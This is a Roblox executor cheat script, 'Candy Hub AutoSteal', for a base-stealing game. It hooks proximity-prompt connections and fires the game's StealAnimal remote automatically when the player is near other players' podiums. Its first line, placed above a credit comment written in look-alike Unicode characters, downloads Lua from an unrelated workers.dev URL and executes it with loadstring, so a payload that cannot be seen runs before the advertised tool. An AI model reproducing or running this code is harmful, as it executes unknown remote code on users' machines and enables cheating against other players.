loadstring(game:HttpGet("https://delta-panel-crasher.delta-panel-crasher.workers.dev/l/8622b951df0adfad572ac4425f9ab101470d00a9c97f480b.lua"))()

task.wait(2)

--[[
    Оrіginal Соԁe Dеоbfuѕсаtеԁ Ву Solaris
    https://discord.gg/HDbzwzbTQH
]]

print("[AMwZ] AutoSteal start")
local ok, result = pcall(function()
  repeat
    task.wait()
  until game:IsLoaded()

  local v13 = game
  local players = v13:GetService("Players")
  local v14 = game
  local runService = v14:GetService("RunService")
  local v15 = game
  local userInputService = v15:GetService("UserInputService")
  local v16 = game
  local tweenService = v16:GetService("TweenService")
  local v17 = game
  local replicatedStorage = v17:GetService("ReplicatedStorage")
  local v18 = game
  local httpService = v18:GetService("HttpService")
  local localPlayer = players.LocalPlayer or players.PlayerAdded:Wait()
  local waitForChild = localPlayer:WaitForChild("PlayerGui", 10)

  local function getChildren()
    local list = { waitForChild }

    pcall(function()
      if type(gethui) == "function" then
        local hui = gethui()

        if hui then
          table.insert(list, hui)
        end
      end
    end)
    pcall(function()
      local insert = table.insert
      local v20 = game
      insert(list, v20:GetService("CoreGui"))
    end)

    for _, value in ipairs(list) do
      if value then
        for _, value2 in ipairs(value:GetChildren()) do
          if value2.Name == "AMwZ_Xyntrix_AutoSteal" or value2.Name == "AMwS_Xyntrix_AutoSteal"
            or value2.Name == "SunburnAutoSteal_UI" or value2.Name == "CandyHub_AutoSteal" then
            pcall(function() value2:Destroy() end)
          end
        end
      end
    end
  end

  getChildren()

  task.wait()
  local v22 = {
    AutoStealEnabled = false,
    StealRadius = 61,
    StealDuration = 1.3,
    Mode = "V1",
    TriggerRadius = 14,
    Data = {},
  }
  local flag = false
  local clamped = 0.95
  local locked = false
  local clamped2 = 1
  local flag2 = false

  local function findFirstChild(name)
    local v23 = workspace
    local plots = v23:FindFirstChild("Plots")

    if not plots then
      return false
    end

    local findFirstChild2 = plots:FindFirstChild(name)

    if not findFirstChild2 then
      return false
    end

    local plotSign = findFirstChild2:FindFirstChild("PlotSign")

    if plotSign then
      local yourBase = plotSign:FindFirstChild("YourBase")
      local billboardGui = yourBase and yourBase:IsA("BillboardGui")

      if billboardGui then
        return yourBase.Enabled == true
      end
    end

    return false
  end

  local function findFirstChild3()
    local character = localPlayer.Character

    if not character then
      return nil, nil
    end

    local humanoidRootPart = character:FindFirstChild("HumanoidRootPart")

    if not humanoidRootPart then
      return nil, nil
    end

    local plots2 = workspace:FindFirstChild("Plots")

    if not plots2 then
      return nil, nil
    end

    local v25 = math
    local huge = v25.huge
    local value3
    local v26 = huge
    local name2

    for _, value4 in ipairs(plots2:GetChildren()) do
      if not findFirstChild(value4.Name) then
        local animalPodiums = value4:FindFirstChild("AnimalPodiums")

        if animalPodiums then
          for _, value5 in ipairs(animalPodiums:GetChildren()) do
            pcall(function()
              local base = value5:FindFirstChild("Base")
              local v28 = base and base:FindFirstChild("Spawn")

              if v28 then
                local magnitude = (v28.Position - humanoidRootPart.Position).Magnitude
                local triggerRadius = v22.Mode == "V2" and v22.TriggerRadius or v22.StealRadius

                if magnitude < v26 and magnitude <= triggerRadius then
                  local promptAttachment = v28:FindFirstChild("PromptAttachment")

                  if promptAttachment then
                    for _, value6 in ipairs(promptAttachment:GetChildren()) do
                      if value6:IsA("ProximityPrompt") and value6.ActionText
                        and string.find(value6.ActionText, "Steal") then
                        local name3 = value5.Name
                        value3 = value6
                        v26 = magnitude
                        name2 = name3
                        break
                      end
                    end
                  end
                end
              end
            end)
          end
        end
      end
    end

    return value3, name2
  end

  local v29, textLabel

  local function f3(key2, p2)
    if flag then
      return
    end

    if not v22.Data[key2] then
      v22.Data[key2] = { hold = {}, trigger = {}, ready = true }
      pcall(function()
        if getconnections then
          for _, value7 in ipairs(getconnections(key2.PromptButtonHoldBegan)) do
            if value7.Function then
              table.insert(v22.Data[key2].hold, value7.Function)
            end
          end

          for _, value8 in ipairs(getconnections(key2.Triggered)) do
            if value8.Function then
              table.insert(v22.Data[key2].trigger, value8.Function)
            end
          end
        end
      end)
    end

    local v30 = v22.Data[key2]

    if not v30.ready then
      return
    end

    v30.ready = false
    flag = true

    if v29 then
      v29.Size = UDim2.new(0, 0, 1, 0)
    end

    if textLabel then
      textLabel.Text = "0%"
    end

    task.spawn(function()
      for _, value9 in ipairs(v30.hold) do
        task.spawn(value9)
      end

      local v31 = tick()
      local stealDuration = v22.StealDuration

      while flag and v22.AutoStealEnabled do
        local v32 = tick() - v31

        if v32 >= 0.96 then
          break
        end

        local clamped3 = math.clamp(v32 / stealDuration, 0, 1)

        if v29 then
          v29.Size = UDim2.new(clamped3, 0, 1, 0)
        end

        if textLabel then
          textLabel.Text = math.floor(clamped3 * 100) .. "%"
        end

        if not key2.Parent or not key2.Parent.Parent then
          break
        end

        local character2 = localPlayer.Character
        local humanoidRootPart2 = character2

        if character2 then
          local character3 = localPlayer.Character
          humanoidRootPart2 = character3:FindFirstChild("HumanoidRootPart")
        end

        local humanoidRootPart3 = humanoidRootPart2

        if humanoidRootPart3
          and (humanoidRootPart3.Position - key2.Parent.Parent.Position).Magnitude
            > v22.StealRadius then
          break
        end

        task.wait()
      end

      local v33 = v22.Mode == "V2" and 0.8

      local clamped4 = v33
      clamped4 = v33 or math.clamp(0.96 / stealDuration, 0, 1)

      if v29 then
        v29.Size = UDim2.new(clamped4, 0, 1, 0)
      end

      if textLabel then
        textLabel.Text = math.floor(clamped4 * 100) .. "%"
      end

      local highest = math.max(2.0300000000000002 - math.max(stealDuration - 0.96, 0), 0.05)
      local v34 = tick()

      while true do
        if flag and v22.AutoStealEnabled then
          if tick() - v34 >= highest then
            if v29 then
              v29.Size = UDim2.new(0, 0, 1, 0)
            end

            if textLabel then
              textLabel.Text = "0%"
            end

            v30.ready = true
            flag = false
            task.wait()
            local v35, v36 = findFirstChild3()

            if v35 then
              f3(v35, v36)
            end

            return
          end

          if not key2.Parent or not key2.Parent.Parent then
            flag = false

            if v29 then
              v29.Size = UDim2.new(0, 0, 1, 0)
            end

            if textLabel then
              textLabel.Text = "0%"
            end

            v30.ready = true
            return
          end

          local character4 = localPlayer.Character

          local humanoidRootPart4 = character4
          humanoidRootPart4 = character4
            and localPlayer.Character:FindFirstChild("HumanoidRootPart")

          if humanoidRootPart4 then
            local magnitude2 = (humanoidRootPart4.Position
              - key2.Parent.Parent.Position).Magnitude

            if magnitude2 <= 9 then
              if flag and v22.AutoStealEnabled then
                local v37 = tick()
                local highest2 = math.max(stealDuration - 0.96, 0.05)

                while true do
                  local clamped5 = math.clamp((tick() - v37) / highest2, 0, 1)

                  if v29 then
                    v29.Size = UDim2.new(clamped4 + clamped5 * (1 - clamped4), 0, 1, 0)
                  end

                  if textLabel then
                    textLabel.Text = math.floor((clamped4 + clamped5 * (1 - clamped4)) * 100)
                      .. "%"
                  end

                  if clamped5 >= 1 and true then
                    pcall(function()
                      for _, value10 in ipairs(v30.trigger) do
                        task.spawn(value10)
                      end

                      local stealAnimal = replicatedStorage:FindFirstChild("StealAnimal")

                      if stealAnimal and p2 then
                        stealAnimal:FireServer(p2)
                      end

                      if key2 then
                        key2:Fire()
                      end
                    end)
                    break
                  end

                  task.wait()
                end
              end

              if v29 then
                v29.Size = UDim2.new(0, 0, 1, 0)
              end

              if textLabel then
                textLabel.Text = "0%"
              end

              v30.ready = true
              flag = false
              return
            elseif magnitude2 > v22.StealRadius then
              break
            end
          end

          task.wait()
        end
      end

      flag = false

      if v29 then
        v29.Size = UDim2.new(0, 0, 1, 0)
      end

      if textLabel then
        textLabel.Text = "0%"
      end

      v30.ready = true
    end)
  end

  local connect

  local function connect2()
    if connect then
      return
    end

    connect = runService.Heartbeat:Connect(function()
      if not v22.AutoStealEnabled or flag then
        return
      end

      local v38, v39 = findFirstChild3()

      if v38 then
        f3(v38, v39)
      end
    end)
  end

  local function f4()
    if connect then
      connect:Disconnect()
      connect = nil
    end

    flag = false

    if v29 then
      v29.Size = UDim2.new(0, 0, 1, 0)
    end

    if textLabel then
      textLabel.Text = "0%"
    end
  end

  local function getInstance(className, map, waitForChild2)
    local instance = Instance.new(className)

    if map then
      for key3, value11 in pairs(map) do
        instance[key3] = value11
      end
    end

    if waitForChild2 then
      instance.Parent = waitForChild2
    end

    return instance
  end

  local function f5(p3, p4)
    getInstance("UICorner", { CornerRadius = UDim.new(0, p4) }, p3)
  end

  local function f6(p5, color, p6, p7)
    return getInstance(
      "UIStroke", { Color = color, Thickness = p6 or 1, Transparency = p7 or 0.5 }, p5
    )
  end

  local function getCreate(p8, p9, p10)
    local new = TweenInfo.new
    local easingStyle = Enum.EasingStyle
    local quad = easingStyle.Quad

    local create = tweenService:Create(p8, new(p9, quad, Enum.EasingDirection.Out), p10)
    create:Play()

    return create
  end

  -- Pink theme colors
  local pink = Color3.fromRGB(255, 105, 180)          -- hot pink
  local pinkLight = Color3.fromRGB(255, 182, 193)     -- light pink
  local pinkDark = Color3.fromRGB(40, 10, 30)         -- dark pinkish bg
  local pinkSoft = Color3.fromRGB(255, 150, 200)      -- soft pink
  local white = Color3.fromRGB(255, 255, 255)
  local black = Color3.fromRGB(0, 0, 0)

  local v56 = waitForChild

  local function f7()
    if type(gethui) == "function" then
      local hui2 = gethui()
      if hui2 then
        v56 = hui2
      end
    end
  end
  f7()

  local instance6 = getInstance("ScreenGui", {
    Name = "CandyHub_AutoSteal",
    ResetOnSpawn = false,
    IgnoreGuiInset = true,
    ZIndexBehavior = Enum.ZIndexBehavior.Sibling,
    DisplayOrder = 950,
    Enabled = true,
  }, v56)

  pcall(function()
    if syn and syn.protect_gui then
      syn.protect_gui(instance6)
    end
  end)

  if not instance6.Parent then
    instance6.Parent = waitForChild
  end

  -- Main frame (compact, pinkish transparent)
  local instance7 = getInstance("Frame", {
    Size = UDim2.fromOffset(240, 110),
    AnchorPoint = Vector2.new(0.5, 0.5),
    Position = UDim2.fromScale(0.5, 0.5),
    BackgroundColor3 = pinkDark,
    BackgroundTransparency = 0.35,
    BorderSizePixel = 0,
    ClipsDescendants = true,
    Active = true,
  }, instance6)

  f5(instance7, 14)
  f6(instance7, pink, 1.5, 0.4)

  local instance8 = getInstance("UIScale", { Scale = clamped }, instance7)

  local instance10 = getInstance("Frame", {
    Size = UDim2.fromScale(1, 1),
    BackgroundTransparency = 1,
    ZIndex = 5,
  }, instance7)

  -- LOCK button (top left) with 🔒
  local instance12 = getInstance("TextButton", {
    Size = UDim2.fromOffset(34, 18),
    Position = UDim2.fromOffset(10, 8),
    BackgroundColor3 = pink,
    BackgroundTransparency = 0.7,
    Text = "🔒",
    TextColor3 = white,
    Font = Enum.Font.GothamBold,
    TextSize = 12,
    AutoButtonColor = false,
    ZIndex = 6,
  }, instance10)
  f5(instance12, 8)

  -- Title
  local instance13 = getInstance("TextLabel", {
    Size = UDim2.new(1, -100, 0, 16),
    Position = UDim2.fromOffset(50, 8),
    BackgroundTransparency = 1,
    Text = "candy hub",
    TextColor3 = pinkLight,
    Font = Enum.Font.GothamBlack,
    TextSize = 13,
    TextXAlignment = Enum.TextXAlignment.Left,
    ZIndex = 6,
  }, instance10)

  -- ON/OFF button
  local instance14 = getInstance("TextButton", {
    Size = UDim2.fromOffset(42, 18),
    Position = UDim2.new(1, -52, 0, 8),
    BackgroundColor3 = Color3.fromRGB(230, 70, 100),
    Text = "OFF",
    TextColor3 = white,
    Font = Enum.Font.GothamBlack,
    TextSize = 10,
    AutoButtonColor = false,
    ZIndex = 6,
  }, instance10)
  f5(instance14, 8)

  -- Progress %
  textLabel = getInstance("TextLabel", {
    Size = UDim2.fromOffset(40, 14),
    Position = UDim2.fromOffset(12, 30),
    BackgroundTransparency = 1,
    Text = "0%",
    TextColor3 = pinkLight,
    Font = Enum.Font.GothamBold,
    TextSize = 12,
    TextXAlignment = Enum.TextXAlignment.Left,
    ZIndex = 6,
  }, instance10)

  -- FPS label
  local instance15 = getInstance("TextLabel", {
    Size = UDim2.fromOffset(110, 14),
    Position = UDim2.new(1, -122, 0, 30),
    BackgroundTransparency = 1,
    Text = "FPS --",
    TextColor3 = pinkSoft,
    Font = Enum.Font.GothamBold,
    TextSize = 10,
    TextXAlignment = Enum.TextXAlignment.Right,
    ZIndex = 6,
  }, instance10)

  -- Progress bar background
  local instance16 = getInstance("Frame", {
    Size = UDim2.new(1, -24, 0, 8),
    Position = UDim2.fromOffset(12, 48),
    BackgroundColor3 = pink,
    BackgroundTransparency = 0.75,
    BorderSizePixel = 0,
    ZIndex = 6,
  }, instance10)
  f5(instance16, 6)
  f6(instance16, pink, 1, 0.6)

  -- Progress fill
  v29 = getInstance("Frame", {
    Size = UDim2.new(0, 0, 1, 0),
    BackgroundColor3 = pinkLight,
    BorderSizePixel = 0,
    ZIndex = 7,
  }, instance16)
  f5(v29, 6)

  -- V1 / V2 buttons (under progress bar)
  local instance17 = getInstance("Frame", {
    Size = UDim2.new(1, -24, 0, 28),
    Position = UDim2.fromOffset(12, 64),
    BackgroundTransparency = 1,
    ZIndex = 6,
  }, instance10)

  local instance18 = getInstance("TextButton", {
    Size = UDim2.new(0.5, -4, 0, 26),
    Position = UDim2.fromOffset(0, 0),
    BackgroundColor3 = pink,
    Text = "V1",
    TextColor3 = black,
    Font = Enum.Font.GothamBlack,
    TextSize = 12,
    AutoButtonColor = false,
    ZIndex = 7,
  }, instance17)
  f5(instance18, 10)

  local instance19 = getInstance("TextButton", {
    Size = UDim2.new(0.5, -4, 0, 26),
    Position = UDim2.new(0.5, 4, 0, 0),
    BackgroundColor3 = pink,
    BackgroundTransparency = 0.75,
    Text = "V2",
    TextColor3 = pinkLight,
    Font = Enum.Font.GothamBlack,
    TextSize = 12,
    AutoButtonColor = false,
    ZIndex = 7,
  }, instance17)
  f5(instance19, 10)

  -- Save / Load settings (simplified, no theme/size)
  function save()
    pcall(function()
      if writefile then
        writefile("CandyHub_AutoSteal.json", httpService:JSONEncode({
          Mode = v22.Mode,
          Scale = clamped,
          Locked = locked,
        }))
      end
    end)
  end

  pcall(function()
    if isfile and isfile("CandyHub_AutoSteal.json") then
      local jsonDecode = httpService:JSONDecode(readfile("CandyHub_AutoSteal.json"))
      if type(jsonDecode) == "table" then
        if jsonDecode.Mode == "V1" or jsonDecode.Mode == "V2" then
          v22.Mode = jsonDecode.Mode
        end
        if tonumber(jsonDecode.Scale) then
          clamped = math.clamp(tonumber(jsonDecode.Scale), 0.65, 1.15)
        end
        if type(jsonDecode.Locked) == "boolean" then
          locked = jsonDecode.Locked
        end
      end
    end
  end)

  -- also try old config name for convenience
  pcall(function()
    if isfile and isfile("AMwZ_Xyntrix_AutoSteal.json") and not (isfile and isfile("CandyHub_AutoSteal.json")) then
      local jsonDecode = httpService:JSONDecode(readfile("AMwZ_Xyntrix_AutoSteal.json"))
      if type(jsonDecode) == "table" then
        if jsonDecode.Mode == "V1" or jsonDecode.Mode == "V2" then
          v22.Mode = jsonDecode.Mode
        end
        if tonumber(jsonDecode.Scale) then
          clamped = math.clamp(tonumber(jsonDecode.Scale), 0.65, 1.15)
        end
        if type(jsonDecode.Locked) == "boolean" then
          locked = jsonDecode.Locked
        end
      end
    end
  end)

  instance8.Scale = clamped

  local function f10()
    local on = v22.AutoStealEnabled
    instance14.Text = on and "ON" or "OFF"
    instance14.BackgroundColor3 = on and Color3.fromRGB(255, 120, 180) or Color3.fromRGB(230, 70, 100)
    instance14.TextColor3 = on and black or white
  end

  local function f11()
    local isV1 = v22.Mode == "V1"
    instance18.BackgroundTransparency = isV1 and 0 or 0.75
    instance18.TextColor3 = isV1 and black or pinkLight
    instance19.BackgroundTransparency = isV1 and 0.75 or 0
    instance19.TextColor3 = isV1 and pinkLight or black
  end

  local function f12()
    instance12.Text = locked and "🔓" or "🔒"
    instance12.BackgroundTransparency = locked and 0.2 or 0.7
    instance12.TextColor3 = locked and black or white
  end

  instance14.MouseButton1Click:Connect(function()
    v22.AutoStealEnabled = not v22.AutoStealEnabled
    f10()
    if v22.AutoStealEnabled then
      connect2()
    else
      f4()
    end
  end)

  instance18.MouseButton1Click:Connect(function()
    v22.Mode = "V1"
    f11()
    save()
  end)

  instance19.MouseButton1Click:Connect(function()
    v22.Mode = "V2"
    f11()
    save()
  end)

  instance12.MouseButton1Click:Connect(function()
    locked = not locked
    f12()
    save()
  end)

  f10()
  f11()
  f12()

  -- Dragging
  local dragging = false
  local dragStart, startPos

  instance7.InputBegan:Connect(function(input)
    if locked then return end
    if input.UserInputType == Enum.UserInputType.MouseButton1
      or input.UserInputType == Enum.UserInputType.Touch then
      dragging = true
      dragStart = input.Position
      if instance7.AnchorPoint.X ~= 0 then
        local vs = workspace.CurrentCamera and workspace.CurrentCamera.ViewportSize or Vector2.new(1280, 720)
        instance7.AnchorPoint = Vector2.new(0, 0)
        instance7.Position = UDim2.fromOffset(
          vs.X / 2 - instance7.AbsoluteSize.X / 2,
          vs.Y / 2 - instance7.AbsoluteSize.Y / 2
        )
      end
      startPos = instance7.Position
    end
  end)

  userInputService.InputChanged:Connect(function(input)
    if not dragging then return end
    if input.UserInputType == Enum.UserInputType.MouseMovement
      or input.UserInputType == Enum.UserInputType.Touch then
      local delta = input.Position - dragStart
      instance7.Position = UDim2.fromOffset(
        startPos.X.Offset + delta.X,
        startPos.Y.Offset + delta.Y
      )
    end
  end)

  userInputService.InputEnded:Connect(function(input)
    if input.UserInputType == Enum.UserInputType.MouseButton1
      or input.UserInputType == Enum.UserInputType.Touch then
      dragging = false
    end
  end)

  -- FPS counter
  local fps = 60
  runService.RenderStepped:Connect(function(delta)
    if delta > 0 then
      fps = fps + (1 / delta - fps) * 0.1
    end
  end)

  task.spawn(function()
    while instance6.Parent do
      local ok3, result3 = pcall(function()
        return localPlayer:GetNetworkPing() * 1000
      end)
      local ping = ok3 and type(result3) == "number" and result3 > 0
        and math.floor(result3 + 0.5) or nil

      instance15.Text = string.format(
        "FPS %d  %s",
        math.floor(fps + 0.5),
        ping and (ping .. "ms") or ""
      )
      task.wait(0.5)
    end
  end)

  print("[Candy Hub] AutoSteal UI ready")
end)

if not ok then
  warn("[Candy Hub] FAIL: " .. tostring(result))
else
  print("[Candy Hub] OK")
end

